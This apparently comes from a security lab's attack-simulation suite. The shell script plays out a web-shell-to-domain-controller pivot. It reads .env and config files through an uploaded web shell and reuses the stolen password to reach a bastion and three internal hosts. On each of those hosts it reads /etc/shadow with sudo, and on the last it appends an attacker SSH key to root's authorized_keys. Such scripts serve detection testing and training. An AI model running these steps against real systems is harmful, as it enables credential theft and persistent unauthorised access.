#!/bin/sh
# The showcase pivot (T1505.003 -> T1021.004): web shell on web01, steal the password, jump to the
# bastion, then move host by host across the internal network. Each step reaches one more server.
STEP_TOTAL=5; . /lab/attacks/lib.sh
use_ip
shell=$(pick 1 uploads/cmd.php uploads/up.php)
step "Reading credentials through the web shell on web01"
for c in "whoami" "cat+/var/www/.env" "cat+config.php"; do hit "/$shell?cmd=$c"; nap; done
step "Jumping from the internet to the bastion with the stolen password"
break_in bastion "id; hostname"
step "Pivoting through the bastion to the app server (app01)"
hop app01 "hostname; id; sudo /usr/bin/cat /etc/shadow > /dev/null"
step "Pivoting on to the domain controller (dc01)"
hop dc01 "hostname; id; sudo /usr/bin/cat /etc/shadow > /dev/null"
step "Reaching the file server (files01) and leaving a key behind"
hop files01 "hostname; id; sudo /bin/sh -c 'echo attacker-key >> /root/.ssh/authorized_keys'"
say "attacker now has access across web01 -> bastion -> app01 -> dc01 -> files01"
done_attack "lateral movement finished"
